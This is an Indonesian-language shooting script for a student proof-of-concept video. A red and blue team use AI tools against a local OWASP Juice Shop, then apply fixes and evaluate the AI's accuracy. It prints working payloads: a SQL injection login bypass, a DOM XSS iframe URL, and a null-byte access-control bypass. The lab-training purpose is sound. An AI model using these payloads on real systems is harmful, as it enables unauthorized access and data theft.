# Naskah Video PoC — Langkah demi Langkah (target ±12 menit)

Menggantikan `VIDEO_STORYBOARD.md` (yang masih berasumsi Docker/DVWA/Ollama).
**A** = anggota Red Team, **B** = anggota Blue Team. Narasi dalam tanda kutip dibaca apa adanya atau disesuaikan.

---

## 0. Persiapan (tidak direkam)

### 0.1 Layar dan keamanan
- [ ] Resolusi 1080p, font terminal dan VS Code ≥ 16pt, zoom browser 125%.
- [ ] **Jangan pernah membuka `.env` atau `~/.config/shell_gpt/.sgptrc` saat merekam** (berisi API key).
- [ ] Tutup tab/notifikasi pribadi. Matikan notifikasi Windows (Focus Assist).
- [ ] Siapkan slide dari Canva: judul, ruang lingkup, arsitektur (diagram §2.1 laporan), tabel evaluasi AI (§5.2), kesimpulan.

### 0.2 Reset target (agar notifikasi "challenge solved" muncul lagi saat direkam)
Hentikan instance lama — PowerShell:
```powershell
Get-NetTCPConnection -LocalPort 3001,8081 -State Listen | ForEach-Object { Stop-Process -Id $_.OwningProcess -Force }
```

### 0.3 Buka 4 jendela terminal (Windows Terminal, beri nama tab)
| Tab | Shell | Perintah awal |
|---|---|---|
| **T1 juice** | Git Bash | `cd /d/Kuliah/juice-shop && PORT=3001 npm start` (tunggu `Server listening on port 3001`) |
| **T2 proxy** | Git Bash | `cd /d/Kuliah/ai-redblue-lab && node blue/proxy.js` |
| **T3 bash** | Git Bash | `cd /d/Kuliah/ai-redblue-lab && clear` |
| **T4 ai** | **PowerShell** (sgpt butuh console Windows asli) | `cd D:\Kuliah\ai-redblue-lab; $env:PYTHONUTF8=1; $env:PYTHONIOENCODING="utf-8"; cls` |

Browser: tab 1 `http://127.0.0.1:3001` (klik **Dismiss** pada dialog welcome dan **Me want it!** pada cookie banner), tab 2 kosong.
VS Code: buka `docs/REMEDIATION.md`, `blue/proxy.js`, `../juice-shop/routes/login.ts`, `../juice-shop/server.ts`.

### 0.4 Aturan rate limit Groq (penting)
Free tier = 8.000 token/menit. **Beri jeda ≥ 60 detik antar perintah AI.** Jika jawaban kosong, tunggu 1 menit lalu ulangi. Jeda dipotong saat editing.
Cadangan bila demo live gagal: tampilkan file hasil yang sudah ada di `evidence/` (lihat Lampiran C laporan).

---

## Scene 1 — Pembukaan (0:00–0:45) · A + B · Slide

**Layar:** slide judul → slide ruang lingkup.

A: "Halo, kami dari kelompok ___. Video ini adalah proof of concept otomasi Red Team dan Blue Team menggunakan model AI. Kami memakai Shell GPT dan Agentic Bug Hunter dengan backend Groq, model gpt-oss-20b."

B: "Targetnya OWASP Juice Shop, aplikasi yang sengaja dibuat rentan, berjalan di localhost milik kami sendiri. Tidak ada sistem pihak ketiga yang diserang, sesuai UU ITE Pasal 30. Kami akan menunjukkan empat kerentanan, perbaikannya, dan evaluasi jujur seberapa akurat AI-nya."

---

## Scene 2 — Lingkungan lab (0:45–1:45) · B · Slide + terminal + browser

**Layar:** slide arsitektur → T1 (log `Server listening on port 3001`) → T2 (`proxy http://127.0.0.1:8081 -> 127.0.0.1:3001`) → browser tab 1.

B: "Juice Shop versi 20.5.0 kami jalankan native dengan Node.js di port 3001, tanpa Docker karena keterbatasan disk. Di port 8081 ada reverse proxy buatan Blue Team yang memakai helmet — ini yang nanti jadi bukti perbaikan di Round 2. Jadi port 3001 adalah kondisi *sebelum*, 8081 kondisi *sesudah*."

---

## Scene 3 — Backend AI dan role (1:45–2:45) · A · T4 + VS Code

**Layar:** VS Code `roles/redteam.json`, lalu T4.

A: "Kami membuat dua role. Role redteam dibatasi hanya boleh ke 127.0.0.1 port 3001 dan 8081, dan formatnya selalu: kategori OWASP, satu perintah aman, dan seperti apa hasil positifnya. Role blueteam memberi root cause, aturan deteksi, dan perbaikan."

T4:
```powershell
.\.venv\Scripts\sgpt.exe --temperature 1 "say OK"
```

A: "Catatan penting: sgpt kami jalankan dengan `--no-interaction` dan eksekusi otomatis dimatikan. AI hanya menyarankan perintah — manusia yang mereview dan menjalankan."

---

## Scene 4 — Red Team: AI menyarankan, manusia memverifikasi (2:45–5:15) · A · T4 + T3

### 4a. Minta saran SQLi ke AI (T4)
```powershell
.\.venv\Scripts\sgpt.exe --temperature 1 --role redteam --no-interaction "Suggest a safe curl test for SQL injection on the Juice Shop login API POST http://127.0.0.1:3001/rest/user/login (JSON body with email and password)."
```
A: "AI menyarankan payload `admin@example.com' OR '1'='1`. Kita review dulu, lalu jalankan."

### 4b. Jalankan saran AI (T3) — **gagal**
```bash
curl -s -X POST http://127.0.0.1:3001/rest/user/login -H 'Content-Type: application/json' -d "{\"email\":\"admin@example.com' OR '1'='1\",\"password\":\"test\"}"; echo
```
A: "Hasilnya *Invalid email or password*. Payload AI gagal, karena operator AND dievaluasi lebih dulu dari OR, jadi pengecekan password tetap berlaku. Ini catatan pertama untuk evaluasi AI."

> Jika AI kali ini menyarankan payload yang berbeda, jalankan saja sarannya dan ceritakan hasilnya apa adanya.

### 4c. Payload yang benar (T3) — **berhasil**
```bash
curl -s -X POST http://127.0.0.1:3001/rest/user/login -H 'Content-Type: application/json' -d "{\"email\":\"' OR 1=1--\",\"password\":\"x\"}" | cut -c1-120; echo
```
A: "Dengan `' OR 1=1` diikuti komentar `--`, sisa query dibuang dan server mengembalikan token JWT."

Lalu tunjukkan isi token di VS Code: `evidence/red/F-001_sqli.txt` (bagian bawah: `id 1`, `admin@juice-sh.op`, `role admin`).
A: "Kami login sebagai admin tanpa password. Ini temuan F-001, SQL Injection, severity High."

**Versi visual (opsional, 20 detik):** di browser buka Login, email `' OR 1=1--`, password apa saja → masuk sebagai admin.

---

## Scene 5 — Red Team: XSS, headers, /ftp (5:15–6:45) · A · Browser + T3

### 5a. F-002 DOM XSS (browser tab 2)
Tempel di address bar:
```
http://127.0.0.1:3001/#/search?q=<iframe src="javascript:alert(`xss`)">
```
A: "Alert muncul, dan Juice Shop sendiri menampilkan *You successfully solved a challenge: DOM XSS*. Ini F-002, severity Medium."
A: "Menariknya, AI menyarankan menguji XSS ini pakai curl. Itu tidak mungkin berhasil, karena bagian setelah tanda pagar tidak pernah dikirim ke server — DOM XSS hanya bisa dibuktikan di browser."

### 5b. F-003 Security headers (T3)
```bash
curl -sI http://127.0.0.1:3001/
```
A: "Tidak ada Content-Security-Policy, tidak ada Strict-Transport-Security, tidak ada Referrer-Policy. Ini F-003, severity Low — dan untuk yang ini saran AI tepat."

### 5c. F-004 /ftp (browser)
Buka `http://127.0.0.1:3001/ftp` → klik `acquisitions.md`.
A: "Direktori /ftp bisa di-list tanpa login, dan dokumen bertanda *confidential* bisa dibaca."

T3:
```bash
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:3001/ftp/package.json.bak
curl -s http://127.0.0.1:3001/ftp/package.json.bak%2500.md | head -5
```
A: "File .bak diblok dengan 403, tapi dengan poison null byte `%2500` filternya dilewati dan isinya keluar. Ini F-004, Broken Access Control, severity Medium."

---

## Scene 6 — Red Team: Agentic Bug Hunter (6:45–7:45) · A · T3

A: "Agentic Bug Hunter punya pipeline hunt otomatis, tapi di Windows native pipeline itu tidak jalan: ia butuh Linux dan tool seperti nuclei dan httpx. Jadi kami pakai tahap AI-nya, yaitu validate — 7 pertanyaan triase untuk tiap temuan."

T3 (jalankan, lalu potong waktu tunggu saat editing):
```bash
set -a; . ./.env; set +a; export PYTHONUTF8=1
.venv/Scripts/bughunter --provider groq --model openai/gpt-oss-20b --no-banner validate "Exposed /ftp directory on local lab app (OWASP Juice Shop at http://127.0.0.1:3001, authorized lab). GET /ftp returns a directory listing. GET /ftp/acquisitions.md returns a document marked confidential, unauthenticated. /ftp/package.json.bak returns 403 but /ftp/package.json.bak%2500.md returns the file."
```
> **Perintah `. ./.env` tidak menampilkan key — aman. Jangan `cat .env`.**

A (sorot jawaban Q1–Q7): "Lihat: hampir semua jawaban YES — bisa dieksploitasi, berdampak, bahkan Q7 bilang *triager would view this as a real bug*. Tapi verdict-nya DROP. AI-nya kontradiktif dan membuang temuan nyata — ini false negative."

> Bila hasil live berbeda (misalnya SUBMIT), tunjukkan hasil live, lalu buka `evidence/red/bughunter-validate-20261204-223515/F-004.txt`: "Pada run sebelumnya hasilnya DROP — jawaban AI tidak konsisten antar run."

---

## Scene 7 — Blue Team: analisis log dengan AI (7:45–9:00) · B · T3 + VS Code

B: "Sekarang dari sisi Blue Team. Kami berikan access log Juice Shop ke AI. Log mentahnya terlalu besar untuk free tier Groq, jadi script kami meringkasnya dulu."

T3:
```bash
bash scripts/05_blue_log_analysis.sh
```
B (sambil scroll hasil): "AI benar menandai request null byte dan burst login dari curl. Tapi ia menyebut login itu brute force — padahal SQL injection, hanya saja body request tidak tercatat di log. Dan empat request yang ia anggap serangan, seperti `/rest/admin/application-configuration`, sebenarnya trafik normal saat halaman Juice Shop dimuat — false positive."

VS Code `../juice-shop/server.ts`, tunjukkan baris 292 lalu 368:
B: "Temuan yang tidak dilihat AI: semua serangan ke /ftp tidak tercatat sama sekali. Logger dipasang di baris 368, setelah route /ftp di baris 292. Ini celah logging — OWASP A09. AI tidak bisa menganalisis apa yang tidak ada di log."

---

## Scene 8 — Blue Team: perbaikan (9:00–10:00) · B · VS Code

1. `../juice-shop/routes/login.ts` baris 34 → lalu `docs/REMEDIATION.md` bagian F-001.
   B: "Root cause SQLi: input disambung langsung ke string SQL. Perbaikannya parameterized query dengan bind parameter."
2. `docs/REMEDIATION.md` bagian F-002.
   B: "XSS: `bypassSecurityTrustHtml` mematikan sanitasi Angular. Hapus, pakai interpolasi biasa. Lapisan kedua: CSP."
3. `blue/proxy.js`.
   B: "Untuk demo live, proxy ini menambahkan header keamanan lewat helmet dan menolak semua akses ke /ftp, termasuk varian null byte."

---

## Scene 9 — Round 2: serangan yang sama diulang (10:00–11:00) · A + B · Browser + T3

Browser tab 2:
```
http://127.0.0.1:8081/#/search?q=<iframe src="javascript:alert(`xss`)">
```
A: "Payload yang sama lewat proxy: tidak ada alert. CSP memblokirnya." (Opsional: F12 → Console → tunjukkan pesan *Content Security Policy*.)

Buka `http://127.0.0.1:8081/ftp` → **Forbidden**.

T3:
```bash
curl -sI http://127.0.0.1:8081/ | grep -iE 'content-security|strict-transport|referrer-policy'
bash scripts/06_retest.sh
```
B: "Script retest menjalankan uji yang sama ke port 3001 dan 8081. XSS, header, dan /ftp sudah FIXED. SQL injection masih VULNERABLE di 8081 — dan itu memang benar: proxy tidak bisa memperbaiki query di dalam aplikasi, perbaikannya harus di kode."

Opsional: B menyebut efek samping — "CSP default ikut merusak ikon dan banner cookie, jadi di produksi policy-nya harus disetel."

---

## Scene 10 — Evaluasi AI (11:00–11:45) · A + B · Slide tabel §5.2 laporan

A: "Rangkuman kinerja AI. sgpt red team: benar untuk header dan /ftp, tapi payload SQLi-nya gagal, metode XSS-nya salah, dan contoh null byte-nya false positive — path dan header-nya dikarang."
B: "sgpt blue team: 4 false positive dan salah mengidentifikasi SQLi sebagai brute force. Bug Hunter: SQLi dan XSS divalidasi dengan benar, tapi temuan /ftp yang nyata malah di-DROP."
A: "Kami juga mencatat masalah teknis: di Windows, gpt-oss pada temperature 0 bisa mengembalikan jawaban kosong karena semua token habis untuk reasoning."

---

## Scene 11 — Kesimpulan (11:45–12:15) · A + B · Slide

B: "Kesimpulannya: AI mempercepat pembuatan draf perintah, analisis, dan perbaikan, tapi belum bisa dipercaya sebagai penguji otonom. Setiap keluaran AI harus diverifikasi manusia terhadap target nyata."
A: "Laporan lengkap, bukti, dan script ada di repositori kami. Terima kasih."

---

## Setelah merekam
- [ ] Editing: percepat jeda AI 4–8×, potong waktu tunggu rate limit, blur jika ada key yang tidak sengaja tampil.
- [ ] Cek ulang seluruh frame: tidak ada `.env`, `.sgptrc`, atau `gsk_...` yang terlihat.
- [ ] Upload ke YouTube (unlisted/public sesuai ketentuan), uji link di jendela private.
- [ ] Isi link video di header `docs/REPORT.md` dan timestamp tiap scene di Lampiran D.
- [ ] Rotasi Groq API key setelah tugas selesai.
